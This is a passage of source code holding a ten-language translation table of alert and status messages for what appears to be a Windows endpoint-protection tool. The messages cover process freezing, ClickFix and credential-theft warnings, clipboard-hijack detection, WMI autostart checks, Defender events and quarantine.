     " (altijd toegestaan)", " (sempre permitido)", " (zawsze dozwolone)", " (her zaman izinli)", " (всегда разрешено)"),
    (" + Starter eingefroren: ", " + launcher frozen: ", " + lanzador congelado: ", " + lanceur gelé : ",
     " + programma di avvio congelato: ", " + startprogramma bevroren: ", " + iniciador congelado: ",
     " + program uruchamiający zamrożony: ", " + başlatıcı donduruldu: ", " + запускающий процесс заморожен: "),
    (" + Starter beendet: ", " + launcher killed: ", " + lanzador finalizado: ", " + lanceur arrêté : ",
     " + programma di avvio terminato: ", " + startprogramma beëindigd: ", " + iniciador encerrado: ",
     " + program uruchamiający zakończony: ", " + başlatıcı sonlandırıldı: ", " + запускающий процесс завершён: "),
    ("Starter von PID {0} mit eingefroren: ", "Launcher of PID {0} frozen too: ", "Lanzador del PID {0} también congelado: ",
     "Lanceur du PID {0} gelé aussi : ", "Programma di avvio del PID {0} congelato anch'esso: ",
     "Startprogramma van PID {0} ook bevroren: ", "Iniciador do PID {0} também congelado: ",
     "Program uruchamiający PID {0} również zamrożony: ", "PID {0} başlatıcısı da donduruldu: ",
     "Запускающий процесс PID {0} тоже заморожен: "),
    ("Programm war schon beendet", "program had already exited", "el programa ya había terminado",
     "le programme s'était déjà arrêté", "il programma era già terminato", "programma was al afgesloten",
     "o programa já tinha encerrado", "program już się zakończył", "program zaten kapanmıştı", "программа уже завершилась"),
    ("Zugriff verweigert", "Access denied", "Acceso denegado", "Accès refusé", "Accesso negato", "Toegang geweigerd",
     "Acesso negado", "Odmowa dostępu", "Erişim reddedildi", "Доступ запрещён"),
    ("wurde von aussen wieder aufgetaut - sofort beendet", "was resumed from outside - killed at once",
     "fue reanudado desde fuera - finalizado de inmediato", "a été dégelé de l'extérieur - arrêté immédiatement",
     "è stato scongelato dall'esterno - terminato subito", "is van buitenaf weer ontdooid - direct beëindigd",
     "foi descongelado de fora - encerrado na hora", "został odmrożony z zewnątrz - natychmiast zakończony",
     "dışarıdan çözüldü - hemen sonlandırıldı", "был разморожен извне - сразу завершён"),
    ("Verdaechtiger Befehl aus Ausfuehren-Dialog/Explorer (ClickFix?)", "Suspicious command from Run dialog/Explorer (ClickFix?)",
     "Comando sospechoso desde el cuadro Ejecutar/Explorer (¿ClickFix?)",
     "Commande suspecte depuis la boîte Exécuter/l'Explorateur (ClickFix ?)",
     "Comando sospetto dalla finestra Esegui/Esplora file (ClickFix?)",
     "Verdachte opdracht uit dialoogvenster Uitvoeren/Verkenner (ClickFix?)",
     "Comando suspeito da caixa Executar/Explorador (ClickFix?)", "Podejrzane polecenie z okna Uruchom/Eksploratora (ClickFix?)",
     "Çalıştır iletişim kutusundan/Gezgin'den şüpheli komut (ClickFix?)",
     "Подозрительная команда из окна «Выполнить»/Проводника (ClickFix?)"),
    ("liest echte Passwoerter/Cookies von", "reads real passwords/cookies of", "lee contraseñas/cookies reales de",
     "lit de vrais mots de passe/cookies de", "legge password/cookie reali di", "leest echte wachtwoorden/cookies van",
     "lê senhas/cookies reais de", "odczytuje prawdziwe hasła/ciasteczka z", "gerçek parolaları/çerezleri okuyor:",
     "читает настоящие пароли/cookie из"),
    (" - NICHT eingefroren (Skript-Programm). Warst du es nicht: Programm beenden und PC scannen",
     " - NOT frozen (script program). If it wasn't you: kill the program and scan your PC",
     " - NO congelado (programa de script). Si no fuiste tú: cierra el programa y analiza el PC",
     " - PAS gelé (programme de script). Si ce n'était pas vous : arrêtez le programme et analysez le PC",
     " - NON congelato (programma di script). Se non sei stato tu: chiudi il programma e scansiona il PC",
     " - NIET bevroren (scriptprogramma). Was jij het niet: programma beëindigen en pc scannen",
     " - NÃO congelado (programa de script). Se não foi você: encerre o programa e verifique o PC",
     " - NIE zamrożono (program skryptowy). Jeśli to nie ty: zamknij program i przeskanuj PC",
     " - DONDURULMADI (betik programı). Sen değilsen: programı kapat ve bilgisayarı tara",
     " - НЕ заморожено (программа-сценарий). Если это не вы: завершите программу и проверьте ПК"),
    (" liest {0} (erlaubt)", " reads {0} (allowed)", " lee {0} (permitido)", " lit {0} (autorisé)", " legge {0} (consentito)",
     " leest {0} (toegestaan)", " lê {0} (permitido)", " odczytuje {0} (dozwolone)", " {0} okuyor (izinli)",
     " читает {0} (разрешено)"),
    (" liest die Festplatte roh (", " reads the disk directly (", " lee el disco en bruto (", " lit le disque en accès brut (",
     " legge il disco in modo diretto (", " leest de schijf rechtstreeks (", " lê o disco diretamente (",
     " odczytuje dysk bezpośrednio (", " diski doğrudan okuyor (", " читает диск напрямую ("),
    ("kontaktiert ", "contacts ", "contacta con ", "contacte ", "contatta ", "maakt contact met ", "contata ", "łączy się z ",
     "şuna bağlanıyor: ", "обращается к "),
    (" - typischer Versandweg von Datendieben. NICHT eingefroren. Kennst du das Programm nicht: beenden und PC scannen",
     " - a typical exfiltration route of data thieves. NOT frozen. If you don't know the program: kill it and scan your PC",
     " - vía típica de envío de los ladrones de datos. NO congelado. Si no conoces el programa: ciérralo y analiza el PC",
     " - voie d'envoi typique des voleurs de données. PAS gelé. Si vous ne connaissez pas le programme : arrêtez-le et analysez le PC",
     " - via tipica di invio dei ladri di dati. NON congelato. Se non conosci il programma: chiudilo e scansiona il PC",
     " - typische verzendroute van datadieven. NIET bevroren. Ken je het programma niet: beëindigen en pc scannen",
     " - rota típica de envio de ladrões de dados. NÃO congelado. Se você não conhece o programa: encerre-o e verifique o PC",
     " - typowa droga wysyłki złodziei danych. NIE zamrożono. Jeśli nie znasz programu: zamknij go i przeskanuj PC",
     " - veri hırsızlarının tipik gönderim yolu. DONDURULMADI. Programı tanımıyorsan: kapat ve bilgisayarı tara",
     " - типичный канал отправки у похитителей данных. НЕ заморожено. Если не знаете программу: завершите её и проверьте ПК"),
    (") fragt {0} ab", ") queries {0}", ") consulta {0}", ") interroge {0}", ") interroga {0}", ") vraagt {0} op",
     ") consulta {0}", ") odpytuje {0}", ") {0} adresini sorguluyor", ") запрашивает {0}"),
    ("veraendert/loescht viele Dateien in kurzer Zeit ({0} in {1} s) - Ransomware?",
     "changes/deletes many files in a short time ({0} in {1} s) - ransomware?",
     "cambia/borra muchos archivos en poco tiempo ({0} en {1} s) - ¿ransomware?",
     "modifie/supprime beaucoup de fichiers en peu de temps ({0} en {1} s) - rançongiciel ?",
     "modifica/elimina molti file in poco tempo ({0} in {1} s) - ransomware?",
     "wijzigt/verwijdert veel bestanden in korte tijd ({0} in {1} s) - ransomware?",
     "altera/exclui muitos arquivos em pouco tempo ({0} em {1} s) - ransomware?",
     "zmienia/usuwa wiele plików w krótkim czasie ({0} w {1} s) - ransomware?",
     "kısa sürede çok sayıda dosyayı değiştiriyor/siliyor ({1} sn'de {0}) - fidye yazılımı?",
     "изменяет/удаляет много файлов за короткое время ({0} за {1} с) - программа-вымогатель?"),
    ("Ransomware?", "ransomware?", "¿ransomware?", "rançongiciel ?", "ransomware?", "ransomware?", "ransomware?", "ransomware?",
     "fidye yazılımı?", "программа-вымогатель?"),
    ("PowerShell-Skript stiehlt Passwoerter/Cookies und sendet sie ins Internet",
     "PowerShell script steals passwords/cookies and sends them out",
     "Un script de PowerShell roba contraseñas/cookies y las envía a Internet",
     "Un script PowerShell vole des mots de passe/cookies et les envoie sur Internet",
     "Uno script PowerShell ruba password/cookie e li invia su Internet",
     "PowerShell-script steelt wachtwoorden/cookies en stuurt ze naar internet",
     "Script do PowerShell rouba senhas/cookies e os envia para a Internet",
     "Skrypt PowerShell kradnie hasła/ciasteczka i wysyła je do internetu",
     "PowerShell betiği parolaları/çerezleri çalıp internete gönderiyor",
     "Сценарий PowerShell крадёт пароли/cookie и отправляет их в интернет"),
    ("stiehlt Passwoerter/Cookies und sendet sie ins Internet", "steals passwords/cookies and sends them out",
     "roba contraseñas/cookies y las envía a Internet", "vole des mots de passe/cookies et les envoie sur Internet",
     "ruba password/cookie e li invia su Internet", "steelt wachtwoorden/cookies en stuurt ze naar internet",
     "rouba senhas/cookies e os envia para a Internet", "kradnie hasła/ciasteczka i wysyła je do internetu",
     "parolaları/çerezleri çalıp internete gönderiyor", "крадёт пароли/cookie и отправляет их в интернет"),
    ("PowerShell-Skript", "PowerShell script", "Script de PowerShell", "Script PowerShell", "Script PowerShell",
     "PowerShell-script", "Script do PowerShell", "Skrypt PowerShell", "PowerShell betiği", "Сценарий PowerShell"),
    ("hat deine kopierte {0}-Adresse gegen eine fremde ausgetauscht (Krypto-Dieb). Zwischenablage geleert - kopiere die "
     "Adresse neu und pruefe sie",
     "swapped your copied {0} address for someone else's (crypto thief). Clipboard cleared - copy the address again and check it",
     "cambió tu dirección {0} copiada por otra ajena (ladrón de criptomonedas). Portapapeles vaciado - copia la dirección "
     "de nuevo y compruébala",
     "a remplacé votre adresse {0} copiée par une autre (voleur de cryptomonnaie). Presse-papiers vidé - copiez à nouveau "
     "l'adresse et vérifiez-la",
     "ha sostituito il tuo indirizzo {0} copiato con uno estraneo (ladro di criptovalute). Appunti svuotati - copia di nuovo "
     "l'indirizzo e controllalo",
     "heeft je gekopieerde {0}-adres vervangen door een vreemd adres (cryptodief). Klembord geleegd - kopieer het adres "
     "opnieuw en controleer het",
     "trocou o endereço {0} que você copiou por outro (ladrão de criptomoedas). Área de transferência limpa - copie o "
     "endereço de novo e confira",
     "podmienił skopiowany adres {0} na cudzy (złodziej kryptowalut). Schowek wyczyszczony - skopiuj adres ponownie i sprawdź go",
     "kopyaladığın {0} adresini başkasınınkiyle değiştirdi (kripto hırsızı). Pano temizlendi - adresi yeniden kopyala "
     "ve kontrol et",
     "подменил скопированный адрес {0} на чужой (криптовор). Буфер обмена очищен - скопируйте адрес заново и проверьте его"),
    ("Zwischenablage-Pruefung fehlgeschlagen: ", "Clipboard check failed: ", "Error en la comprobación del portapapeles: ",
     "Échec de la vérification du presse-papiers : ", "Controllo degli appunti non riuscito: ", "Klembordcontrole mislukt: ",
     "Falha na verificação da área de transferência: ", "Sprawdzanie schowka nie powiodło się: ", "Pano denetimi başarısız: ",
     "Ошибка проверки буфера обмена: "),
    ("Zwischenablage-Ereignisse nicht verfuegbar, frage stattdessen ab: ", "Clipboard events not available, polling instead: ",
     "Eventos del portapapeles no disponibles, se consulta periódicamente: ",
     "Événements du presse-papiers indisponibles, interrogation régulière à la place : ",
     "Eventi degli appunti non disponibili, controllo periodico: ",
     "Klembordgebeurtenissen niet beschikbaar, in plaats daarvan periodiek opvragen: ",
     "Eventos da área de transferência indisponíveis, consultando periodicamente: ",
     "Zdarzenia schowka niedostępne, zamiast tego odpytywanie: ",
     "Pano olayları kullanılamıyor, bunun yerine düzenli sorgulanıyor: ",
     "События буфера обмена недоступны, вместо этого опрос: "),
    # ---- WMI and autostart
    ("Versteckter Autostart ueber WMI angelegt: ", "Hidden autostart created via WMI: ",
     "Inicio automático oculto creado mediante WMI: ", "Démarrage automatique caché créé via WMI : ",
     "Avvio automatico nascosto creato tramite WMI: ", "Verborgen autostart via WMI aangemaakt: ",
     "Inicialização automática oculta criada via WMI: ", "Ukryty autostart utworzony przez WMI: ",
     "WMI üzerinden gizli otomatik başlatma oluşturuldu: ", "Скрытый автозапуск создан через WMI: "),
    ("(WMI-Autostart) ist Schadsoftware - Defender hat sie entfernt", "(WMI autostart) is malware - Defender removed it",
     "(inicio automático WMI) es malware - Defender lo eliminó",
     "(démarrage automatique WMI) est un logiciel malveillant - Defender l'a supprimé",
     "(avvio automatico WMI) è malware - Defender lo ha rimosso", "(WMI-autostart) is malware - Defender heeft het verwijderd",
     "(inicialização automática WMI) é malware - o Defender o removeu",
     "(autostart WMI) to złośliwe oprogramowanie - Defender je usunął",
     "(WMI otomatik başlatma) kötü amaçlı yazılım - Defender kaldırdı",
     "(автозапуск WMI) - вредоносная программа, Defender её удалил"),
    (") ist Schadsoftware - Defender hat sie entfernt", ") is malware - Defender removed it", ") es malware - Defender lo eliminó",
     ") est un logiciel malveillant - Defender l'a supprimé", ") è malware - Defender lo ha rimosso",
     ") is malware - Defender heeft het verwijderd", ") é malware - o Defender o removeu",
     ") to złośliwe oprogramowanie - Defender je usunął", ") kötü amaçlı yazılım - Defender kaldırdı",
     ") - вредоносная программа, Defender её удалил"),
    ("(Autostart ", "(autostart ", "(inicio automático ", "(démarrage automatique ", "(avvio automatico ", "(autostart ",
     "(inicialização automática ", "(autostart ", "(otomatik başlatma ", "(автозапуск "),
    ("Autostart", "Autostart", "Inicio automático", "Démarrage automatique", "Avvio automatico", "Autostart",
     "Inicialização automática", "Autostart", "Otomatik başlatma", "Автозапуск"),
    ("Autostart-Ordner\\", "Startup folder\\", "Carpeta de inicio\\", "Dossier de démarrage\\",
     "Cartella Esecuzione automatica\\", "Opstartmap\\", "Pasta de inicialização\\", "Folder autostartu\\",
     "Başlangıç klasörü\\", "Папка автозагрузки\\"),
    ("Aufgabe \\", "Task \\", "Tarea \\", "Tâche \\", "Attività \\", "Taak \\", "Tarefa \\", "Zadanie \\", "Görev \\",
     "Задача \\"),
    ("hosts-Datei: ", "hosts file: ", "archivo hosts: ", "fichier hosts : ", "file hosts: ", "hosts-bestand: ", "arquivo hosts: ",
     "plik hosts: ", "hosts dosyası: ", "файл hosts: "),
    ("Ereignis-Verbraucher ", "Event consumer ", "Consumidor de eventos ", "Consommateur d'événements ", "Consumer di eventi ",
     "Gebeurtenisconsumer ", "Consumidor de eventos ", "Konsument zdarzeń ", "Olay tüketicisi ", "Потребитель событий "),
    ("Schnelle Reaktion nicht moeglich (Fehler ", "Fast reaction not possible (error ", "Reacción rápida no posible (error ",
     "Réaction rapide impossible (erreur ", "Reazione rapida non possibile (errore ", "Snelle reactie niet mogelijk (fout ",
     "Reação rápida não é possível (erro ", "Szybka reakcja niemożliwa (błąd ", "Hızlı tepki mümkün değil (hata ",
     "Быстрая реакция невозможна (ошибка "),
    ("Schnelle Reaktion wieder aktiv", "Fast reaction active again", "Reacción rápida activa de nuevo",
     "Réaction rapide de nouveau active", "Reazione rapida di nuovo attiva", "Snelle reactie weer actief",
     "Reação rápida ativa de novo", "Szybka reakcja znów aktywna", "Hızlı tepki yeniden etkin", "Быстрая реакция снова активна"),
    ("\n... weitere Stellen im Protokoll", "\n... more locations in the log", "\n... más ubicaciones en el registro",
     "\n... autres emplacements dans le journal", "\n... altre posizioni nel registro", "\n... meer locaties in het logboek",
     "\n... mais locais no log", "\n... więcej miejsc w dzienniku", "\n... diğer konumlar günlükte",
     "\n... другие места в журнале"),
    ("\n... und ", "\n... and ", "\n... y ", "\n... et ", "\n... e ", "\n... en ", "\n... e ", "\n... i ", "\n... ve ", "\n... и ещё "),
    (" weitere (siehe Protokoll)", " more (see log)", " más (ver el registro)", " de plus (voir le journal)",
     " altri (vedi il registro)", " meer (zie logboek)", " a mais (veja o log)", " więcej (zobacz dziennik)",
     " tane daha (günlüğe bak)", " (см. журнал)"),
    ("Herkunft PID ", "Origin PID ", "Origen PID ", "Origine PID ", "Origine PID ", "Herkomst PID ", "Origem PID ",
     "Pochodzenie PID ", "Köken PID ", "Происхождение PID "),
    (" | Ordner ", " | Folder ", " | Carpeta ", " | Dossier ", " | Cartella ", " | Map ", " | Pasta ", " | Folder ",
     " | Klasör ", " | Папка "),
    (" | Starter ", " | Started by ", " | Iniciado por ", " | Lancé par ", " | Avviato da ", " | Gestart door ",
     " | Iniciado por ", " | Uruchomiony przez ", " | Başlatan ", " | Запущен из "),
    ("hat sich in den Autostart eingetragen. Warst du das nicht, ist es verdaechtig.",
     "added itself to autostart. If that wasn't you, it is suspicious.",
     "se ha añadido al inicio automático. Si no fuiste tú, es sospechoso.",
     "s’est ajouté au démarrage automatique. Si ce n’était pas vous, c’est suspect.",
     "si è aggiunto all’avvio automatico. Se non sei stato tu, è sospetto.",
     "heeft zich aan autostart toegevoegd. Was jij dat niet, dan is het verdacht.",
     "adicionou-se à inicialização automática. Se não foi você, é suspeito.",
     "dodał się do autostartu. Jeśli to nie ty, to podejrzane.",
     "kendini otomatik başlatmaya ekledi. Sen değilsen şüpheli.",
     "добавил себя в автозапуск. Если это были не вы, это подозрительно."),
    ("\nNicht verifiziert. Hast du gerade nichts installiert, ist das verdaechtig. Defender prueft die Dateien.",
     "\nNot verified. If you didn't just install something, this is suspicious. Defender is checking the files.",
     "\nNo verificado. Si no acabas de instalar nada, esto es sospechoso. Defender está revisando los archivos.",
     "\nNon vérifié. Si vous n'avez rien installé à l'instant, c'est suspect. Defender vérifie les fichiers.",
     "\nNon verificato. Se non hai appena installato nulla, è sospetto. Defender sta controllando i file.",
     "\nNiet geverifieerd. Heb je net niets geïnstalleerd, dan is dit verdacht. Defender controleert de bestanden.",
     "\nNão verificado. Se você não acabou de instalar nada, isto é suspeito. O Defender está verificando os arquivos.",
     "\nNiezweryfikowane. Jeśli przed chwilą nic nie instalowałeś, to podejrzane. Defender sprawdza pliki.",
     "\nDoğrulanmadı. Az önce bir şey yüklemediysen bu şüpheli. Defender dosyaları kontrol ediyor.",
     "\nНе проверено. Если вы только что ничего не устанавливали, это подозрительно. Defender проверяет файлы."),
    ("Neue Autostart-Eintraege: ", "New autostart entries: ", "Nuevas entradas de inicio automático: ",
     "Nouvelles entrées de démarrage automatique : ", "Nuove voci di avvio automatico: ", "Nieuwe autostartvermeldingen: ",
     "Novas entradas de inicialização automática: ", "Nowe wpisy autostartu: ", "Yeni otomatik başlatma girdileri: ",
     "Новые записи автозапуска: "),
    ("Autostart-Pruefung fehlgeschlagen: ", "Autostart check failed: ", "Error en la comprobación del inicio automático: ",
     "Échec de la vérification du démarrage automatique : ", "Controllo dell'avvio automatico non riuscito: ",
     "Autostartcontrole mislukt: ", "Falha na verificação da inicialização automática: ",
     "Sprawdzanie autostartu nie powiodło się: ", "Otomatik başlatma denetimi başarısız: ", "Ошибка проверки автозапуска: "),
    ("Autostart einrichten fehlgeschlagen: ", "Setting up autostart failed: ", "Error al configurar el inicio automático: ",
     "Échec de la configuration du démarrage automatique : ", "Configurazione dell'avvio automatico non riuscita: ",
     "Autostart instellen mislukt: ", "Falha ao configurar a inicialização automática: ",
     "Nie udało się skonfigurować autostartu: ", "Otomatik başlatma kurulamadı: ", "Не удалось настроить автозапуск: "),
    ("Autostart entfernen fehlgeschlagen: ", "Removing autostart failed: ", "Error al quitar el inicio automático: ",
     "Échec de la suppression du démarrage automatique : ", "Rimozione dell'avvio automatico non riuscita: ",
     "Autostart verwijderen mislukt: ", "Falha ao remover a inicialização automática: ", "Nie udało się usunąć autostartu: ",
     "Otomatik başlatma kaldırılamadı: ", "Не удалось удалить автозапуск: "),
    # ---- Defender
    ("hat Schadsoftware gefunden und entfernt - Details in Windows-Sicherheit > Schutzverlauf",
     "found and removed malware - details in Windows Security > Protection history",
     "encontró y eliminó malware - detalles en Seguridad de Windows > Historial de protección",
     "a trouvé et supprimé un logiciel malveillant - détails dans Sécurité Windows > Historique de protection",
     "ha trovato e rimosso malware - dettagli in Sicurezza di Windows > Cronologia protezione",
     "heeft malware gevonden en verwijderd - details in Windows-beveiliging > Beveiligingsgeschiedenis",
     "encontrou e removeu malware - detalhes em Segurança do Windows > Histórico de proteção",
     "znalazł i usunął złośliwe oprogramowanie - szczegóły w Zabezpieczenia Windows > Historia ochrony",
     "kötü amaçlı yazılım buldu ve kaldırdı - ayrıntılar Windows Güvenliği > Koruma geçmişi bölümünde",
     "нашёл и удалил вредоносную программу - подробности в «Безопасность Windows» > «Журнал защиты»"),
    ("hat Schadsoftware gefunden: {0} in {1}", "found malware: {0} in {1}", "encontró malware: {0} en {1}",
     "a trouvé un logiciel malveillant : {0} dans {1}", "ha trovato malware: {0} in {1}", "heeft malware gevonden: {0} in {1}",
     "encontrou malware: {0} em {1}", "znalazł złośliwe oprogramowanie: {0} w {1}",
     "kötü amaçlı yazılım buldu: {1} içinde {0}", "нашёл вредоносную программу: {0} в {1}"),
    ("hat Schadsoftware entfernt/blockiert: {0} in {1}", "removed/blocked malware: {0} in {1}",
     "eliminó/bloqueó malware: {0} en {1}", "a supprimé/bloqué un logiciel malveillant : {0} dans {1}",
     "ha rimosso/bloccato malware: {0} in {1}", "heeft malware verwijderd/geblokkeerd: {0} in {1}",
     "removeu/bloqueou malware: {0} em {1}", "usunął/zablokował złośliwe oprogramowanie: {0} w {1}",
     "kötü amaçlı yazılımı kaldırdı/engelledi: {1} içinde {0}", "удалил/заблокировал вредоносную программу: {0} в {1}"),
    ("konnte {0} in {1} NICHT entfernen - PC neu starten und Offline-Scan",
     "{0} in {1} - could not remove it, restart the PC and run an offline scan",
     "NO pudo eliminar {0} en {1} - reinicia el PC y haz un análisis sin conexión",
     "n'a PAS pu supprimer {0} dans {1} - redémarrez le PC et lancez une analyse hors ligne",
     "NON è riuscito a rimuovere {0} in {1} - riavvia il PC ed esegui una scansione offline",
     "kon {0} in {1} NIET verwijderen - pc opnieuw starten en offline scan uitvoeren",
     "NÃO conseguiu remover {0} em {1} - reinicie o PC e faça uma verificação offline",
     "NIE mógł usunąć {0} w {1} - uruchom ponownie PC i wykonaj skanowanie offline",
     "{1} içindeki {0} KALDIRILAMADI - bilgisayarı yeniden başlat ve çevrimdışı tarama yap",
     "НЕ смог удалить {0} в {1} - перезагрузите ПК и запустите автономную проверку"),
    ("hat verdaechtiges Verhalten erkannt: {0} in {1}", "detected suspicious behaviour: {0} in {1}",
     "detectó un comportamiento sospechoso: {0} en {1}", "a détecté un comportement suspect : {0} dans {1}",
     "ha rilevato un comportamento sospetto: {0} in {1}", "heeft verdacht gedrag gedetecteerd: {0} in {1}",
     "detectou comportamento suspeito: {0} em {1}", "wykrył podejrzane zachowanie: {0} w {1}",
     "şüpheli davranış algıladı: {1} içinde {0}", "обнаружил подозрительное поведение: {0} в {1}"),
    ("hat eine verdaechtige Aktion blockiert (Angriffsflaechen-Regel): ",
     "blocked a suspicious action (attack surface reduction rule): ",
     "bloqueó una acción sospechosa (regla de reducción de la superficie de ataque): ",
     "a bloqué une action suspecte (règle de réduction de la surface d'attaque) : ",
     "ha bloccato un'azione sospetta (regola di riduzione della superficie di attacco): ",
     "heeft een verdachte actie geblokkeerd (regel voor kwetsbaarheidsreductie): ",
     "bloqueou uma ação suspeita (regra de redução da superfície de ataque): ",
     "zablokował podejrzaną akcję (reguła zmniejszania obszaru podatnego na ataki): ",
     "şüpheli bir eylemi engelledi (saldırı yüzeyini azaltma kuralı): ",
     "заблокировал подозрительное действие (правило сокращения направлений атак): "),
    ("Echtzeitschutz wurde AUSGESCHALTET (wenn du es nicht warst: Angriff!)",
     "Real-time protection was TURNED OFF (if it wasn't you: attack!)",
     "La protección en tiempo real se DESACTIVÓ (si no fuiste tú: ¡ataque!)",
     "La protection en temps réel a été DÉSACTIVÉE (si ce n'était pas vous : attaque !)",
     "La protezione in tempo reale è stata DISATTIVATA (se non sei stato tu: attacco!)",
     "Realtimebeveiliging is UITGESCHAKELD (was jij het niet: aanval!)",
     "A proteção em tempo real foi DESLIGADA (se não foi você: ataque!)",
     "Ochronę w czasie rzeczywistym WYŁĄCZONO (jeśli to nie ty: atak!)",
     "Gerçek zamanlı koruma KAPATILDI (sen değilsen: saldırı!)",
     "Защита в реальном времени ВЫКЛЮЧЕНА (если это не вы: атака!)"),
    ("Virensuche wurde ausgeschaltet", "Virus scanning was turned off", "El análisis de virus se desactivó",
     "L'analyse antivirus a été désactivée", "La scansione antivirus è stata disattivata", "Virusscan is uitgeschakeld",
     "A verificação de vírus foi desligada", "Skanowanie antywirusowe wyłączono", "Virüs taraması kapatıldı",
     "Проверка на вирусы выключена"),
    ("Manipulationsschutz hat einen Versuch blockiert, Defender abzuschalten",
     "Tamper protection blocked an attempt to turn off Defender",
     "La protección contra alteraciones bloqueó un intento de desactivar Defender",
     "La protection contre les falsifications a bloqué une tentative de désactiver Defender",
     "La protezione antimanomissione ha bloccato un tentativo di disattivare Defender",
     "Manipulatiebeveiliging heeft een poging geblokkeerd om Defender uit te schakelen",
     "A proteção contra adulteração bloqueou uma tentativa de desligar o Defender",
     "Ochrona przed naruszeniem zablokowała próbę wyłączenia Defendera",
     "Kurcalama koruması Defender'ı kapatma girişimini engelledi",
     "Защита от подделки заблокировала попытку отключить Defender"),
    ("neue Ausnahme - dort sucht Defender nicht mehr nach Viren: ", "new exclusion - Defender no longer scans there: ",
     "nueva exclusión - Defender ya no busca virus allí: ", "nouvelle exclusion - Defender n'y recherche plus de virus : ",
     "nuova esclusione - Defender non cerca più virus lì: ", "nieuwe uitzondering - Defender zoekt daar niet meer naar virussen: ",
     "nova exclusão - o Defender não procura mais vírus ali: ", "nowe wykluczenie - Defender nie szuka tam już wirusów: ",
     "yeni dışlama - Defender artık orada virüs aramıyor: ", "новое исключение - Defender там больше не ищет вирусы: "),
    ("Schutzfunktion abgeschaltet: ", "Protection feature turned off: ", "Función de protección desactivada: ",
     "Fonction de protection désactivée : ", "Funzione di protezione disattivata: ", "Beveiligingsfunctie uitgeschakeld: ",
     "Função de proteção desligada: ", "Wyłączono funkcję ochrony: ", "Koruma özelliği kapatıldı: ", "Функция защиты отключена: "),
    ("von Defender als Schadsoftware bestaetigt - beendet und in Quarantaene",
     "confirmed as malware by Defender - killed and quarantined",
     "Defender lo confirmó como malware - finalizado y en cuarentena",
     "confirmé comme logiciel malveillant par Defender - arrêté et mis en quarantaine",
     "confermato come malware da Defender - terminato e in quarantena",
     "door Defender bevestigd als malware - beëindigd en in quarantaine",
     "confirmado como malware pelo Defender - encerrado e em quarentena",
     "Defender potwierdził złośliwe oprogramowanie - zakończono i przeniesiono do kwarantanny",
     "Defender kötü amaçlı yazılım olduğunu doğruladı - sonlandırıldı ve karantinaya alındı",
     "Defender подтвердил вредоносную программу - завершена и помещена в карантин"),
    ("nicht moeglich (Defender fehlt oder ist aus)", "not possible (Defender missing or off)",
     "no es posible (Defender falta o está desactivado)", "impossible (Defender absent ou désactivé)",
     "non possibile (Defender mancante o disattivato)", "niet mogelijk (Defender ontbreekt of staat uit)",
     "não é possível (Defender ausente ou desligado)", "niemożliwe (brak Defendera lub jest wyłączony)",
     "mümkün değil (Defender yok veya kapalı)", "невозможно (Defender отсутствует или выключен)"),
    ("Defender-Status nicht lesbar: ", "Defender status not readable: ", "No se puede leer el estado de Defender: ",
     "État de Defender illisible : ", "Stato di Defender non leggibile: ", "Defender-status niet leesbaar: ",
     "Não foi possível ler o status do Defender: ", "Nie można odczytać stanu Defendera: ", "Defender durumu okunamadı: ",
     "Не удаётся прочитать состояние Defender: "),
    ("Monatlicher Defender-Vollscan gestartet (PC ist unbenutzt)", "Monthly Defender full scan started (PC is idle)",
     "Análisis completo mensual de Defender iniciado (el PC no está en uso)",
     "Analyse complète mensuelle Defender lancée (PC inutilisé)",
     "Scansione completa mensile di Defender avviata (PC inattivo)",
     "Maandelijkse volledige Defender-scan gestart (pc wordt niet gebruikt)",
     "Verificação completa mensal do Defender iniciada (PC ocioso)",
     "Rozpoczęto comiesięczne pełne skanowanie Defender (PC nieużywany)",
     "Aylık Defender tam taraması başladı (bilgisayar boşta)",
     "Запущена ежемесячная полная проверка Defender (ПК не используется)"),
    ("Defender-Vollscan abgebrochen - PC wird wieder benutzt, naechster Versuch im Leerlauf",
     "Defender full scan cancelled - PC is in use again, next try when idle",
     "Análisis completo de Defender cancelado - el PC vuelve a usarse, próximo intento en reposo",
     "Analyse complète Defender annulée - le PC est de nouveau utilisé, prochain essai au repos",
     "Scansione completa Defender annullata - il PC è di nuovo in uso, prossimo tentativo quando inattivo",
     "Volledige Defender-scan afgebroken - pc wordt weer gebruikt, volgende poging bij inactiviteit",
     "Verificação completa do Defender cancelada - o PC voltou a ser usado, próxima tentativa quando ocioso",
     "Przerwano pełne skanowanie Defender - PC znów jest używany, następna próba w bezczynności",
     "Defender tam taraması iptal edildi - bilgisayar yeniden kullanılıyor, sonraki deneme boştayken",
     "Полная проверка Defender прервана - ПК снова используется, следующая попытка в простое"),
    ("Defender-Vollscan beendet (Code ", "Defender full scan finished (code ", "Análisis completo de Defender terminado (código ",
     "Analyse complète Defender terminée (code ", "Scansione completa Defender terminata (codice ",
     "Volledige Defender-scan voltooid (code ", "Verificação completa do Defender concluída (código ",
     "Pełne skanowanie Defender zakończone (kod ", "Defender tam taraması bitti (kod ", "Полная проверка Defender завершена (код "),
    # ---- quarantine
    ("Quarantaene abgelehnt: {0} liegt in Wirklichkeit unter {1} (Junction?)",
     "Quarantine refused: {0} actually lies under {1} (junction?)",
     "Cuarentena rechazada: {0} está en realidad en {1} (¿junction?)",
     "Quarantaine refusée : {0} se trouve en réalité sous {1} (junction ?)",
     "Quarantena rifiutata: {0} si trova in realtà in {1} (junction?)",
     "Quarantaine geweigerd: {0} staat in werkelijkheid onder {1} (junction?)",
     "Quarentena recusada: {0} na verdade está em {1} (junction?)",
     "Odmowa kwarantanny: {0} w rzeczywistości leży w {1} (junction?)",
     "Karantina reddedildi: {0} aslında {1} altında (junction?)",
     "Карантин отклонён: {0} на самом деле находится в {1} (junction?)"),
    ("Kopie einer Passwortdatenbank nicht in Quarantaene verschiebbar: {0}",
     "Copy of a password database could not be quarantined: {0}",
     "No se pudo poner en cuarentena la copia de una base de contraseñas: {0}",
     "Impossible de mettre en quarantaine la copie d'une base de mots de passe : {0}",
     "Impossibile mettere in quarantena la copia di un database di password: {0}",
     "Een gekopieerde wachtwoorddatabase kon niet in quarantaine: {0}",
     "Não foi possível pôr em quarentena a cópia de uma base de senhas: {0}",
     "Nie można przenieść do kwarantanny kopii bazy haseł: {0}",
     "Parola veritabanı kopyası karantinaya alınamadı: {0}",
     "Не удалось поместить в карантин копию базы паролей: {0}"),
    ("In Quarantaene: ", "Quarantined: ", "En cuarentena: ", "En quarantaine : ", "In quarantena: ", "In quarantaine: ",
     "Em quarentena: ", "W kwarantannie: ", "Karantinada: ", "В карантине: "),
